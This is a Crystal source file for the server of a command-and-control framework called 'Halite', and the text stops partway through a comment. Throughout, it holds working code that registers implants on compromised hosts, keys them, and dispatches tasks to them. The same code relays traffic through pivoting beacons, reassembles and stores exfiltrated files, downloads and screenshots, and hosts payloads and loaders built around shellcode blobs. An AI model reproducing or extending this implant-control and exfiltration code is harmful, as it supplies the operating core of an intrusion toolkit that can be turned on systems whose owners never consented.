require "kemal"
require "json"
require "./models"
require "./api"

module Halite
  # Result of the transport-agnostic check-in core: a framed wire body
  # (KIND_RESPONSE, or RS_ERROR-only on failure) plus the human-readable
  # message for the transports that stash it (Kemal's 404 re-render).
  # *agent_id* is filled on the success paths (the DNS listener stores it on
  # its reassembly session so it can attribute streamed transfer-progress
  # events to the right implant); error replies leave it nil.
  record CheckinReply, status : Int32, body : Bytes, error : String?,
    agent_id : String? = nil

  # ---------------------------------------------------------- resource caps

  # Ceiling on one chunked result upload's declared total (routes.cr's
  # upload reassembly). The implant slices results far below this (its
  # transport caps are kilobytes; file payloads cap at 4 MiB), so a
  # larger declaration is a rogue/large sender driving unbounded storage.
  MAX_UPLOAD_TOTAL = 16_i64 * 1024 * 1024

  # Ceiling on a result's binary payload (data_b64 base64 TEXT): ~8 MiB
  # decoded, rounded to a 4-char multiple so truncation always lands on a
  # decodable boundary. Bounds the DB row and the screenshots-gallery
  # response (the implant caps file payloads at 4 MiB; PNG screenshots
  # carry the headroom).
  RESULT_DATA_MAX_B64 = 11_184_812

  # ---------------------------------------------------------- response helpers

  # Writes a JSON response built with JSON::Builder.
  private def self.json(env, status = 200, &)
    env.response.content_type = "application/json"
    env.response.status_code = status
    env.response << JSON.build { |b| yield b }
  end

  private def self.error(env, status : Int, message : String)
    # Stash the message so the custom `error 404` handler can re-render it:
    # Kemal raises its CustomException for any handler that leaves the status
    # at 404, discarding the buffered body and invoking the registered 404
    # handler (whose default is an HTML page).
    env.set("halite_error", message) if status == 404
    json(env, status) do |b|
      b.object { b.field "error", message }
    end
  end

  # Renders an APIResult (api.cr) as the HTTP response. The 404 stash
  # mirrors .error: Kemal's custom 404 handler re-renders any response
  # left at 404, discarding the buffered body.
  private def self.api_write(env, result : APIResult)
    if result.status == 404
      env.set("halite_error", result.body["error"]?.try(&.as_s?) || "not found")
    end
    json(env, result.status) { |b| result.body.to_json(b) }
  end

  private def self.parse_json_body(env) : JSON::Any?
    raw = env.params.raw_body
    return nil if raw.empty?
    parsed = JSON.parse(raw)
    # A non-object top level (array/scalar) would raise in every route
    # that indexes the body; the common contract is a JSON object.
    parsed.as_h? ? parsed : nil
  rescue JSON::ParseException
    nil
  end

  # Demotes HTTP::Server::ClientError — the response writer's "the
  # client went away mid-write" signal (EPIPE/ECONNRESET while flushing
  # a response) — to the debug level Crystal's own RequestProcessor
  # already uses for the same event (it rescues ClientError and logs
  # it at debug). The need: Kemal's ExceptionHandler sits OUTSIDE the
  # custom handler chain and logs any escaping exception at ERROR with
  # a full backtrace, so a routine client cancellation — the Qt UI's
  # superseded-poll `reply->abort()`, a browser navigating away
  # mid-download, a reconnect — otherwise prints a ~70-line ERROR block
  # ("Error while writing/flushing data to the client", frames through
  # unbuffered_write/unbuffered_flush) on every occurrence, for an
  # event where delivery is already fine and the connection is being
  # torn down either way.
  #
  # Registered FIRST in register_once, so it is the outermost custom
  # handler and sees the disconnect before ExceptionHandler does. Only
  # the console noise changes: the writer's own rescue has already
  # closed the response output (that is how ClientError is raised), so
  # the RequestProcessor's close above the chain is a no-op exactly as
  # before. The explicit close below is belt-and-braces for a writer
  # that raised before closing its output — without it that residue
  # would re-raise in the RequestProcessor's ensure and escape as an
  # unhandled fiber exception.
  class ClientDisconnectHandler
    include HTTP::Handler

    def call(context : HTTP::Server::Context)
      call_next(context)
    rescue ex : HTTP::Server::ClientError
      Log.debug(exception: ex.cause) {
        "#{context.request.method} #{context.request.path}: client disconnected mid-response"
      }
      begin
        context.response.close
      rescue HTTP::Server::ClientError | IO::Error
      end
    end
  end

  # Streams a payload's built artifact — the response both the operator
  # download route and the payload-hosting port produce (docs/protocol.md
  # "Payload hosting"): raw bytes, octet-stream, attachment disposition
  # with the operator-chosen name. Returns the 404 message when the
  # artifact file is missing (still building / failed / deleted), nil
  # after a successful write. Public: PayloadHostingHandler (a separate
  # file) streams through the same helper so the two cannot drift.
  def self.write_payload_artifact(context : HTTP::Server::Context, payload : Payload) : String?
    path = Builder.payload_file(payload.id, payload.artifact)
    return "payload file not found (status: #{payload.status})" unless File.file?(path)

    context.response.content_type = "application/octet-stream"
    context.response.headers["Content-Disposition"] =
      %{attachment; filename="#{payload.name}"}
    File.open(path) { |file| IO.copy(file, context.response) }
    nil
  end

  # Renders a loader template around a payload's built PIC blob — the
  # loader_id counterpart of write_payload_artifact, shared by the download
  # route and the payload-hosting port so the two surfaces cannot drift.
  # Returns {status, message} on error (400 for a non-bin payload or a
  # template that does not render, 404 when the blob file is missing), nil
  # after a successful write.
  def self.write_rendered_loader(context : HTTP::Server::Context, payload : Payload, loader : Loader) : {Int32, String}?
    unless payload.artifact == "bin"
      return {400, "loader rendering requires a 'bin' artifact (payload #{payload.id} is '#{payload.artifact}')"}
    end
    path = Builder.payload_file(payload.id, "bin")
    return {404, "payload file not found (status: #{payload.status})"} unless File.file?(path)

    rendered =
      begin
        Halite.render_loader(loader, payload, File.read(path).to_slice)
      rescue ex : ArgumentError
        return {400, ex.message || "loader template error"}
      end
    context.response.content_type = "application/octet-stream"
    context.response.headers["Content-Disposition"] =
      %{attachment; filename="#{Halite.rendered_loader_filename(payload, loader)}"}
    context.response.print(rendered)
    nil
  end

  # Byte-limit truncation on a true UTF-8 boundary (the shared helper in
  # models.cr — a naive byte cut would persist invalid UTF-8 into the DB
  # and propagate it through JSON/session replay).
  private def self.truncate(text : String, max_bytes : Int32) : String
    Halite.truncate_utf8(text, max_bytes)
  end

  private def self.query_int(env, name : String, default : Int32) : Int32
    raw = env.params.query[name]?
    return default unless raw
    raw.to_i? || default
  end

  # Public: the listener sockets (ListenerHandler) need it too. Kemal route
  # envs and raw HTTP::Server contexts are the same type.
  def self.client_ip(env) : String?
    address = env.remote_address
    address.is_a?(Socket::IPAddress) ? address.address : nil
  end

  # ------------------------------------------------------------- registration

  def self.register_routes
    register_error_handlers
    register_implant_routes
    register_client_routes
    register_ws_routes
  end

  # Kemal's default 404 handler renders an HTML page, and it hijacks *any*
  # response left at status 404: the buffered body is discarded and the
  # HTML page is written instead (which also ended keep-alive connections).
  # This replacement re-renders the error stashed by .error — as a wire
  # error frame when the request came in on the implant check-in path
  # (see .register_implant_routes) — and falls back to JSON / a generic
  # message for routes that did not match at all.
  private def self.register_error_handlers
    error 404 do |env|
      stored = env.get?("halite_error")
      message = stored.is_a?(String) ? stored : "not found"
      if env.get?("halite_binary").is_a?(Bool)
        env.response.content_type = "application/octet-stream"
        env.response.write Wire.error_frame(message)
        String.new
      else
        env.response.content_type = "application/json"
        JSON.build { |b| b.object { b.field "error", message } }
      end
    end
  end

  # ------------------------------------------------------------------ implant

  private def self.register_implant_routes
    # The main port answers check-ins too — a bypass that keeps working even
    # when a listener is disabled or its socket failed to bind. Listener
    # sockets (see ListenerManager) serve the same path with strict
    # attribution enforced by .process_checkin.
    post "/api/v1/implant/checkin" do |env|
      reply = process_checkin(env.request.headers["X-Agent-Key"]?,
        env.params.raw_body.to_slice, nil, client_ip(env))
      env.response.content_type = "application/octet-stream"
      env.response.status_code = reply.status
      # Kemal's error-404 handler re-renders ANY 404 response (see
      # .register_error_handlers): stash the message plus the binary flag so
      # the check-in's own RS_ERROR frame survives instead of being replaced.
      if reply.status == 404 && reply.error
        env.set("halite_error", reply.error)
        env.set("halite_binary", true)
      else
        # Pin the length (the 404 branch re-renders, so its length is set
        # when the error handler writes): without it Crystal's ResponseWriter
        # falls back to chunked encoding once the body crosses its 32 KiB
        # buffer, and the implant's one-shot HTTP client — which only
        # understands Content-Length — would see the chunk framing in the
        # body and fail the HLT magic check.
        env.response.content_length = reply.body.bytesize.to_i64
      end
      env.response.write reply.body
    end
  end

  # Transport-agnostic check-in core shared by the main port, every listener
  # socket and the DNS transport. *header_key* is the X-Agent-Key header
  # (HTTP transports) or nil (DNS: the key rides in the frame as CI_KEY,
  # which is the fallback below). *listener_id* is nil for main-port traffic
  # (bypass: no attribution, no gating); otherwise the request arrived on
  # that listener's socket and the agent must belong to it — agents created
  # before listeners existed (listener_id NULL) are accepted anywhere.
  # *task_byte_budget* caps the total serialized size of dispatched tasks
  # (DNS: keeps one response inside the transport's chunk caps); overflow
  # tasks stay queued for the next check-in. *task_max_bytes* caps a SINGLE
  # task's resolved size (DNS: the implant aborts an exchange whose
  # response grows past its cap, so a task that cannot fit one response
  # stays queued instead of burning the exchange forever). HTTP passes nil
  # (unlimited).
  # *body* is the raw Halite frame (header + check-in TLV stream); the reply
  # body is always a framed wire response.
  #
  # Beacon->beacon pivot (docs/protocol.md "Pivoting"): *relay_parent* is
  # the id of the agent that relayed this frame through its pivot listener
  # (nil for direct connections). CI_RELAY records in the body carry OTHER
  # implants' complete check-in frames; each is run through this same
  # pipeline recursively and its reply wrapped back as an RS_RELAY record
  # on THIS response. Relay bookkeeping is transient: a child's exchange
  # is one parent check-in, so REL_ID only needs to be unique within the
  # parent's in-flight slots — no server-side relay table.
  # Relay recursion is attacker-controlled through CI_RELAY records. Keep the
  # call depth small enough for Crystal's fiber stack and bound the work one
  # parent can fan out; normal pivot slots are only four per parent.
  RELAY_MAX_DEPTH = 32
  RELAY_MAX_RECORDS = 64

  def self.process_checkin(header_key : String?, body : Bytes,
                           listener_id : String?, client_ip : String?,
                           task_byte_budget : Int64? = nil,
                           task_max_bytes : Int64? = nil,
                           relay_parent : String? = nil,
                           relay_depth : Int32 = 0) : CheckinReply
    if relay_depth > RELAY_MAX_DEPTH
      message = "relay depth limit exceeded"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    payload = Bytes.empty
    checkin =
      begin
        kind, p = Wire.parse_frame(body)
        payload = p
        unless kind == Wire::KIND_CHECKIN
          raise Wire::Error.new("expected a check-in frame, got kind #{kind}")
        end
        Wire.parse_checkin(payload)
      rescue Wire::Error
        nil
      end
    unless checkin
      message = "invalid wire frame"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    # Relay pre-pass over the same body slice: parse_checkin skips CI_RELAY
    # (0x40) as an unknown tag, so a MIXED check-in — the relaying agent's
    # own records plus relayed child frames — parses unchanged here.
    # (parse_relays tolerates malformed inner relay records per-record;
    # the rescue is the belt-and-suspenders boundary for the outer walk.)
    relays =
      begin
        Wire.parse_relays(payload)
      rescue Wire::Error
        [] of Wire::RelayRecord
      end
    if relays.size > RELAY_MAX_RECORDS
      message = "too many relay records"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    agent_id = checkin.agent_id
    if agent_id.nil? || agent_id.empty?
      # No identity yet — a server-built payload registers itself here.
      # A relayed registration attributes the fresh agent to the relaying
      # agent (the child's listener gating applies below as usual).
      return register_from_payload(checkin, listener_id, client_ip, relay_parent)
    end

    agent = store.agent(agent_id)
    unless agent
      message = "unknown agent"
      return CheckinReply.new(404, Wire.error_frame(message), message)
    end

    if listener_id
      # Re-read the row: the socket may be mid-close after a disable, and a
      # deleted listener must not keep serving its agents.
      listener = store.listener(listener_id)
      if listener.nil? || !listener.enabled
        message = "listener disabled"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
      if (owned = agent.listener_id) && owned != listener_id
        message = "wrong listener"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
    end

    key = header_key || checkin.key
    unless key == agent.key
      message = "bad agent key"
      return CheckinReply.new(401, Wire.error_frame(message), message)
    end

    # SMB payloads never fall back to a direct server connection. The marker
    # is immutable registration metadata, so a later direct check-in cannot
    # accidentally turn a pivot-only child into a standalone agent.
    if agent.pivot_only && (relay_parent.nil? || relay_parent.empty?)
      message = "smb agents require relay_parent"
      return CheckinReply.new(403, Wire.error_frame(message), message)
    end

    # first_seen flips from NULL on the first check-in: that is when the
    # provisioned record gets initialized with the implant's identity.
    # Pivot attribution comes first so the agent_updated broadcast below
    # already carries the parent (docs/protocol.md "Pivoting").
    if (parent = relay_parent) && parent != agent_id &&
       agent.parent_agent_id.nil?
      # Set ONCE: a later direct (or differently relayed) check-in never
      # rewrites it; the self-relay guard keeps a looped frame from
      # attributing an agent to itself.
      store.set_agent_parent(agent_id, parent)
    end
    initialized = !agent.first_seen.nil?
    store.touch_agent(agent_id, client_ip, checkin.os_info)

    unless initialized
      if fresh = store.agent(agent_id)
        hub.broadcast do |b|
          b.object do
            b.field "type", "agent_updated"
            b.field "agent" { fresh.to_json(b) }
          end
        end
      end
    end

    unless checkin.results.empty?
      checkin.results.each do |result|
        ingest_result(agent_id, result)
      end
      # Ingesting a sleep result may have just moved the beacon interval;
      # re-read the row so THIS response carries the fresh values instead
      # of the snapshot loaded at the top of the request (the implant
      # overwrites its local sleep/jitter from every response).
      agent = store.agent(agent_id) || agent
    end

    # Chunked result upload (docs/protocol.md "Chunked result uploads"): a
    # check-in may carry one raw slice of a result record too big for the
    # transport to send whole (a screenshot over DNS, say). Slices
    # reassemble per agent, persisted across server restarts; the completed
    # record is ingested exactly like one from `results`. One upload per
    # agent is in flight:
    #   offset == received  -> append the slice (the normal case)
    #   offset == 0         -> restart the upload from byte zero (this also
    #                          replaces a retained COMPLETED session)
    #   offset <  received  -> duplicate retransmission: ack, do not append
    #   offset >  received  -> gap: ack with the server's `received`, which
    #                          tells the implant where to resume from
    # The completed session is RETAINED (not dropped) until the next upload
    # starts: a retransmitted final slice — its `complete` ack was lost —
    # re-acks completion WITHOUT re-ingesting, so the implant is never forced
    # into a full re-upload of the whole result.
    #
    # Resource bounds: the declared total is capped (MAX_UPLOAD_TOTAL —
    # the implant's own slice sizes are far below it), a slice must land at
    # the server's position AND fit the declared total, and the append runs
    # in SQL (Store#upload_append) so the per-slice path never moves the
    # whole accumulated blob (the old Crystal-side concat was quadratic in
    # the upload size). The full blob is read exactly once, at completion.
    upload_task_id : Int64? = nil
    upload_received = 0_i64
    upload_complete = false
    if (up = checkin.upload) && up.total > 0 && up.offset >= 0
      if up.total > MAX_UPLOAD_TOTAL
        # Declared total past the cap: a rogue/large sender must not drive
        # unbounded storage. Drop the upload; the event log shows it.
        store.log_event(agent_id, "orphan_result",
          JSON::Any.new({"task_id" => JSON::Any.new(up.task_id)}))
      else
        progress = store.upload_progress(agent_id)
        upload_total = up.total
        if progress.nil? || up.offset == 0_i64 || progress.task_id != up.task_id
          # Fresh upload: restart at byte zero, or replace the previous
          # (possibly completed) session for this agent.
          store.upload_reset(agent_id, up.task_id, up.total, up.data)
          upload_received = up.data.bytesize.to_i64
          already_complete = false
        else
          upload_total = progress.total
          upload_received = progress.received
          already_complete = upload_received >= upload_total
          if up.offset == upload_received && !already_complete && !up.data.empty? &&
             upload_received + up.data.bytesize.to_i64 <= upload_total
            upload_received = store.upload_append(agent_id, up.data)
          end
        end
        upload_task_id = up.task_id
        upload_complete = upload_received >= upload_total
        if upload_complete && !already_complete
          # This append crossed the total: ingest the reassembled result
          # record exactly once (the full blob is read HERE, once).
          # Retransmissions after this point only re-ack.
          begin
            if (state = store.upload_state(agent_id))
              ingest_result(agent_id, Wire.result_json(state.data))
            end
          rescue Wire::Error
            # Corrupt reassembly: let the operator see the task unfinished
            # rather than looping on a bad upload.
            store.log_event(agent_id, "orphan_result",
              JSON::Any.new({"task_id" => JSON::Any.new(up.task_id)}))
          end
        end
      end
    end

    hub.broadcast do |b|
      b.object do
        b.field "type", "agent_checkin"
        b.field "agent_id", agent_id
        b.field "listener_id", listener_id
        b.field "at", Time.utc.to_rfc3339
      end
    end

    # Webhook hook point (docs/protocol.md "Webhooks"): noisy by design —
    # only webhooks that explicitly list agent_checkin receive it.
    webhooks.emit("agent_checkin", agent_id: agent_id, subject: agent.name,
      detail: JSON::Any.new({
        "agent_id"    => JSON::Any.new(agent_id),
        "listener_id" => JSON::Any.new(listener_id || "main"),
      }))

    tasks = store.dispatch_tasks(agent_id, config.checkin_task_limit,
      task_byte_budget, task_max_bytes)
    tasks.each do |task|
      hub.broadcast do |b|
        b.object do
          b.field "type", "task_dispatched"
          b.field "task" { task.to_json(b) }
        end
      end
      # Persistent console transcript (docs/protocol.md "Session state"):
      # the dispatch line a client replaying the session would show.
      store.session_log(agent_id, 1, session_dispatch_line(task))
    end

    ack =
      if upload_task_id
        Wire::UploadAck.new(upload_task_id,
          upload_complete ? Wire::ACK_STATUS_COMPLETE : Wire::ACK_STATUS_RECEIVED,
          upload_received)
      end

    # Pivot relay: run each relayed child frame through THIS pipeline
    # (recursion — a child relaying a grandchild works the same way). The
    # child's key rides in its own frame (CI_KEY), so header_key is nil;
    # client_ip is the relaying connection's (the only one visible); the
    # child's listener attribution falls out of passing *this* listener_id
    # down (gating applies to the nested call too). Any failure inside the
    # nested call — unknown agent, bad key, malformed frame — comes back
    # as an error reply frame and wraps into RS_RELAY exactly like a
    # success: the parent writes it to the child's socket and the parent
    # session carries on.
    relay_replies = [] of Wire::RelayRecord
    relays.each do |relay|
      nested = process_checkin(nil, relay.frame, listener_id, client_ip,
        task_byte_budget, task_max_bytes, agent_id, relay_depth + 1)
      # nested.body is a COMPLETE response frame (header included) —
      # RS_RELAY's REL_FRAME carries it verbatim.
      relay_replies << Wire::RelayRecord.new(relay.rel_id, nested.body)
    end

    body = Wire.build_response(agent.sleep, agent.jitter, tasks, ack: ack,
      relays: relay_replies)
    CheckinReply.new(200, body, nil, agent_id)
  end

  # First check-in of a server-built payload: the frame carries its payload
  # id (baked in at build time) plus its identity block, and the agent record
  # is created HERE — named after the implant's hostname — with a freshly
  # minted key that rides back as RS_AGENT_ID/RS_KEY (once; the implant keeps
  # it for every later check-in). Every later check-in of the same
  # registration registers a new agent: cloned payloads are new implants.
  # *relay_parent* attributes a registration that arrived relayed through
  # another agent's pivot listener (docs/protocol.md "Pivoting").
  private def self.register_from_payload(checkin : Wire::Checkin, listener_id : String?,
                                         client_ip : String?,
                                         relay_parent : String? = nil) : CheckinReply
    payload_id = checkin.payload_id
    unless payload_id
      message = "agent_id or payload_id is required"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    # Checked conversion: a wire payload_id above Int64::MAX is an
    # unknown payload (the normal 404 path), not a per-request exception
    # — this runs pre-auth on every transport, DNS included.
    payload =
      if payload_id <= Int64::MAX.to_u64
        store.payload(payload_id.to_i64)
      end
    unless payload
      message = "unknown payload"
      return CheckinReply.new(404, Wire.error_frame(message), message)
    end

    # A SMB build is meaningful only as a child of an already authenticated
    # pivot parent. Reject before inserting an agent so a direct first hit
    # cannot leave a partially registered, unreachable child behind.
    pivot_only = payload.transport == "smb"
    if pivot_only && (relay_parent.nil? || relay_parent.empty?)
      message = "smb agents require relay_parent"
      return CheckinReply.new(403, Wire.error_frame(message), message)
    end

    if listener_id
      # Same gating as an established agent: the row is re-read (the socket
      # may be mid-close), and a payload attributed to another listener is
      # rejected. Unattributed payloads (listener deleted) fit anywhere.
      # EXCEPTION — a RELAYED registration: the pivot payload's build-time
      # listener is only an endpoint carrier (the phantom listener at the
      # parent's pivot address the payload is generated from — the child
      # never reaches THAT socket), so the mismatch must not reject; the
      # fresh agent is attributed to the listener the relay arrived on
      # instead (see create_agent below). docs/protocol.md "Pivoting".
      listener = store.listener(listener_id)
      unless listener && listener.enabled
        message = "listener disabled"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
      if (owned = payload.listener_id) && owned != listener_id && !relay_parent
        message = "wrong listener"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
    end

    os_info = checkin.os_info
    hostname = os_info.try(&.as_h?).try(&.["hostname"]?).try(&.as_s?)
    name = hostname ? truncate(hostname.strip, 128) : String.new
    name = "payload-#{payload.id}" if name.empty?

    # A relayed registration on a socket-backed listener belongs to THAT
    # listener. An SMB carrier is different: it has no server socket and must
    # not become a runtime dependency of the child. Keep listener_id NULL and
    # use parent_agent_id for relay attribution; nested gating then relies on
    # the explicit relay parent rather than a phantom carrier row.
    attributed_listener =
      if pivot_only
        nil
      else
        relay_parent && listener_id ? listener_id : payload.listener_id
      end
    agent = store.create_agent(name, payload.sleep, payload.jitter, "",
      attributed_listener, parent_id: relay_parent, pivot_only: pivot_only)
    # Registration *is* the first check-in: initialize the record right away
    # (first_seen, hostname/username/os_info, connection ip).
    store.touch_agent(agent.id, client_ip, os_info)
    store.set_payload_agent(payload.id, agent.id)

    if fresh = store.agent(agent.id)
      hub.broadcast do |b|
        b.object do
          b.field "type", "agent_created"
          b.field "agent" { fresh.to_json(b) }
        end
      end
    end

    # Webhook hook point (docs/protocol.md "Webhooks"): a brand-new implant
    # checked in. No events audit row — the hub broadcast above is the
    # record of it; only webhook *failures* land in the events table.
    webhooks.emit("agent_registered", agent_id: agent.id, subject: name,
      detail: JSON::Any.new({
        "agent_id" => JSON::Any.new(agent.id),
        "name"     => JSON::Any.new(name),
        "ip"       => JSON::Any.new(client_ip || "?"),
      }))

    # The minted key is issued here and never listed again.
    body = Wire.build_response(agent.sleep, agent.jitter, [] of Task,
      issued: {agent.id, agent.key})
    CheckinReply.new(200, body, nil, agent.id)
  end

  # Records one result from a check-in body and broadcasts its completion.
  private def self.ingest_result(agent_id : String, result : JSON::Any) : Nil
    return unless result.as_h?

    task_id = result["task_id"]?.try &.as_i64?
    return unless task_id

    status = result["status"]?.try &.as_s? || "done"
    status = "failed" unless status == "done" || status == "failed"
    exit_code = result["exit_code"]?.try &.as_i?.try &.to_i
    stdout = truncate(result["stdout"]?.try &.as_s? || "", config.max_result_bytes)
    stderr = truncate(result["stderr"]?.try &.as_s? || "", config.max_result_bytes)
    data_b64 = result["data_b64"]?.try &.as_s?
    if (b64 = data_b64) && b64.bytesize > RESULT_DATA_MAX_B64
      # Bound the stored blob / gallery response: truncate on a 4-char
      # boundary so the remainder still decodes (the implant caps file
      # payloads at IMPLANT_MAX_FILE; the cap carries PNG headroom).
      data_b64 = b64[0, RESULT_DATA_MAX_B64 - RESULT_DATA_MAX_B64 % 4]
    end
    # A BOF file exfil (CALLBACK_FILE*) names its payload; the download
    # task's name comes from the task's path arg instead (session_record).
    filename = result["filename"]?.try &.as_s?
    if filename
      filename = truncate(filename, 256)
    end

    if pair = store.record_result(task_id, agent_id, status, exit_code, stdout, stderr, data_b64)
      # A sleep task the implant acknowledged changes its beacon interval.
      # Persist it on the agent row, or the next check-in would hand back
      # the old values and the implant would revert (it re-reads sleep and
      # jitter from every response).
      task = pair[:task]
      if task.type == "sleep" && status == "done"
        if args = task.args.as_h?
          seconds = args["seconds"]?.try &.as_i?
          jitter = args["jitter"]?.try &.as_i?
          seconds = seconds.clamp(1, 86_400) if seconds
          jitter = jitter.clamp(0, 100) if jitter
          store.update_agent(agent_id, sleep_sec: seconds, jitter_pct: jitter) if seconds || jitter
        end
      end

      # Persistent session state (docs/protocol.md "Session state"): the
      # console transcript line plus the per-type snapshots (ps / enum_dir /
      # cd) the client replays when it (re)selects this implant.
      session_record(agent_id, task, pair[:result], status, filename)

      store.log_event(agent_id, "task_complete", JSON::Any.new({
        "task_id" => JSON::Any.new(task_id),
        "status"  => JSON::Any.new(status),
      }))
      hub.broadcast do |b|
        b.object do
          b.field "type", "task_complete"
          b.field "task" { pair[:task].to_json(b) }
          b.field "result" { pair[:result].to_json(b) }
        end
      end

      # Webhook hook point (docs/protocol.md "Webhooks"): the audit row
      # above keeps its historical kind ("task_complete" with the status in
      # the payload); the webhook kind is derived from the status, so a
      # failed task fires task_failed instead.
      webhooks.emit(status == "done" ? "task_complete" : "task_failed",
        agent_id: agent_id, subject: store.agent(agent_id).try(&.name),
        detail: JSON::Any.new({
          "task_id"   => JSON::Any.new(task_id),
          "task_type" => JSON::Any.new(task.type),
          "status"    => JSON::Any.new(status),
          "exit_code" => exit_code.nil? ? JSON::Any.new(nil.as(Int64?)) : JSON::Any.new(exit_code.to_i64),
        }))
    else
      # Result for a task that is unknown or already finished.
      store.log_event(agent_id, "orphan_result", JSON::Any.new({
        "task_id" => JSON::Any.new(task_id),
      }))
    end
  end

  # ------------------------------------------------------------ session state

  # JSON.parse without the exception (nil on malformed input).
  private def self.try_parse_json(text : String) : JSON::Any?
    JSON.parse(text)
  rescue JSON::ParseException
    nil
  end

  # The console transcript line for a dispatched task: task id, type and a
  # compact args preview (no args shows just the type).
  private def self.session_dispatch_line(task : Task) : String
    args = task.args.as_h?
    if args && !args.empty?
      "dispatched task ##{task.id} (#{task.type}) #{task.args.to_json}"
    else
      "dispatched task ##{task.id} (#{task.type})"
    end
  end

  # The one-line summary of a completed enum_dir listing for the console
  # transcript (the raw listing itself rides in agent_dir_listings); falls
  # back to the truncated raw stdout when the JSON does not parse.
  private def self.session_enum_dir_summary(stdout : String) : String
    if (parsed = try_parse_json(stdout)) && (obj = parsed.as_h?)
      entries = obj["entries"]?.try &.as_a? || [] of JSON::Any
      path = obj["path"]?.try &.as_s? || ""
      truncated = obj["truncated"]?.try &.as_bool? || false
      return String.build do |io|
        io << "enum_dir: " << entries.size << (entries.size == 1 ? " entry" : " entries")
        io << " at " << path
        io << " (truncated)" if truncated
      end
    end
    truncate(stdout, 512)
  end

  # Records the persistent session state for one ingested result: a console
  # transcript line (the output an operator console would have shown) plus
  # the per-type snapshots — `ps` stdout, enum_dir listings, the cd working
  # directory and the `downloads` table's pulled files (docs/protocol.md
  # "Session state").
  private def self.session_record(agent_id : String, task : Task, result : TaskResult, status : String, filename : String?) : Nil
    text = String.build do |io|
      io << "task ##{task.id} (#{task.type}) " << status << ":\n"
      if task.type == "enum_dir" && status == "done"
        io << session_enum_dir_summary(result.stdout) << "\n"
      else
        io << result.stdout
        io << "\n" unless result.stdout.empty? || result.stdout.ends_with?('\n')
        io << result.stderr
        io << "\n" unless result.stderr.empty? || result.stderr.ends_with?('\n')
      end
      if (code = result.exit_code) && code != 0
        io << "[exit code: #{code}]\n"
      end
    end
    store.session_log(agent_id, 1, text)

    case task.type
    when "ps"
      store.session_log_process(agent_id, task.id, task.created_at, result.stdout) if status == "done"
    when "enum_dir"
      if status == "done"
        # The resolved absolute path the implant reported (falls back to
        # the requested path when the listing JSON does not carry one).
        path = String.new
        if (parsed = try_parse_json(result.stdout)) && (obj = parsed.as_h?)
          path = obj["path"]?.try &.as_s? || String.new
        end
        if path.empty?
          path = task.args.as_h?.try(&.["path"]?.try &.as_s?) || String.new
        end
        store.session_log_listing(agent_id, path, task.id, task.created_at, result.stdout)
      end
    when "cd"
      # Same value the client remembers (the requested path, Cobalt
      # Strike style): the prompt shows what the operator typed.
      if status == "done"
        if (args = task.args.as_h?)
          if (cwd = args["path"]?.try &.as_s?) && !cwd.empty?
            store.session_set_cwd(agent_id, cwd)
          end
        end
      end
    when "download"
      # The pulled file itself: record it in the `downloads` table so the
      # client's Downloads tab serves it without touching
      # task_results.data_b64 (the result row keeps its base64 copy).
      # A re-run or re-reported result refreshes the row (upsert by
      # task_id). The implant omits RES_DATA for an empty file (the
      # result is still 'done'), so a missing payload records as size 0.
      if status == "done"
        bytes = Bytes.empty
        if (b64 = result.data_b64)
          bytes =
            begin
              Base64.decode_string(b64).to_slice
            rescue Base64::Error | ArgumentError
              Bytes.empty # malformed base64: record the download as empty
            end
        end
        path = task.args.as_h?.try(&.["path"]?.try &.as_s?) || String.new
        store.record_download(agent_id, task.id, path, bytes)
      end
    when "bof"
      # A BOF that exfiltrated a file through the CALLBACK_FILE* shims
      # (implant/src/bof.c) reports it as RES_DATA + RES_FILENAME; land it
      # in the `downloads` table exactly like a `download` result (same
      # basename / sha256 / upsert-by-task rules), so the client's
      # Downloads tab serves it with no extra step. A BOF that only
      # printed output has no data_b64 and records nothing.
      if status == "done" && (b64 = result.data_b64)
        bytes =
          begin
            Base64.decode_string(b64).to_slice
          rescue Base64::Error | ArgumentError
            Bytes.empty # malformed base64: record the download as empty
          end
        name = filename
        name = "bof_#{task.id}.bin" if name.nil? || name.empty?
        store.record_download(agent_id, task.id, name, bytes)
      end
    end
  end

  # Records an operator-authentication event (successful login or a failed
  # attempt) in the audit table AND on the hub, so operator clients show
  # user logins live in their Event Log tab. Server-side event: no agent.
  private def self.record_login_event(kind : String, username : String, ip : String?) : Nil
    store.log_event(nil, kind, JSON::Any.new({
      "username" => JSON::Any.new(username),
      "ip"       => JSON::Any.new(ip || "?"),
    }))
    hub.broadcast do |b|
      b.object do
        b.field "type", kind
        b.field "username", username
        b.field "ip", ip || "?"
        b.field "at", Time.utc.to_rfc3339
      end
    end
    # Webhook hook point (docs/protocol.md "Webhooks").
    webhooks.emit(kind, subject: username, detail: JSON::Any.new({
      "username" => JSON::Any.new(username),
      "ip"       => JSON::Any.new(ip || "?"),
    }))
  end

  # ---------------------------------------------------------- login limiter

  # Public login rate limit: bcrypt is deliberately expensive, so an
  # unauthenticated flood would otherwise spend CPU/DB/hub/webhook
  # capacity per attempt (the audit row alone is unbounded write
  # amplification). Per source IP: at most MAX_LOGIN_ATTEMPTS per window;
  # beyond it the endpoint answers 429 WITHOUT touching bcrypt or the
  # audit log (the bound on audit emission).
  MAX_LOGIN_ATTEMPTS = 10
  LOGIN_WINDOW       = 1.minute

  @@login_attempts = {} of String => {count: Int32, window_start: Time}
  @@login_mutex = Mutex.new

  # True when *ip* exhausted its window (the attempt still counts).
  private def self.login_rate_limited(ip : String) : Bool
    now = Time.utc
    @@login_mutex.synchronize do
      # Opportunistic prune: the table only ever holds one entry per
      # source IP seen within the window.
      if @@login_attempts.size > 1024
        @@login_attempts.reject! { |_, entry| now - entry[:window_start] > LOGIN_WINDOW }
      end
      entry = @@login_attempts[ip]?
      if entry.nil? || now - entry[:window_start] > LOGIN_WINDOW
        @@login_attempts[ip] = {count: 1, window_start: now}
        false
      else
        updated = entry.merge(count: entry[:count] + 1)
        @@login_attempts[ip] = updated
        updated[:count] > MAX_LOGIN_ATTEMPTS
      end
    end
  end

  # ------------------------------------------------------------------ client

  # The HTTP shell over the shared operations in api.cr: parse the body,
  # hand the values over, render the APIResult. One definition per
  # operation, two transports (REST here, MCP in mcp_tools.cr) — they
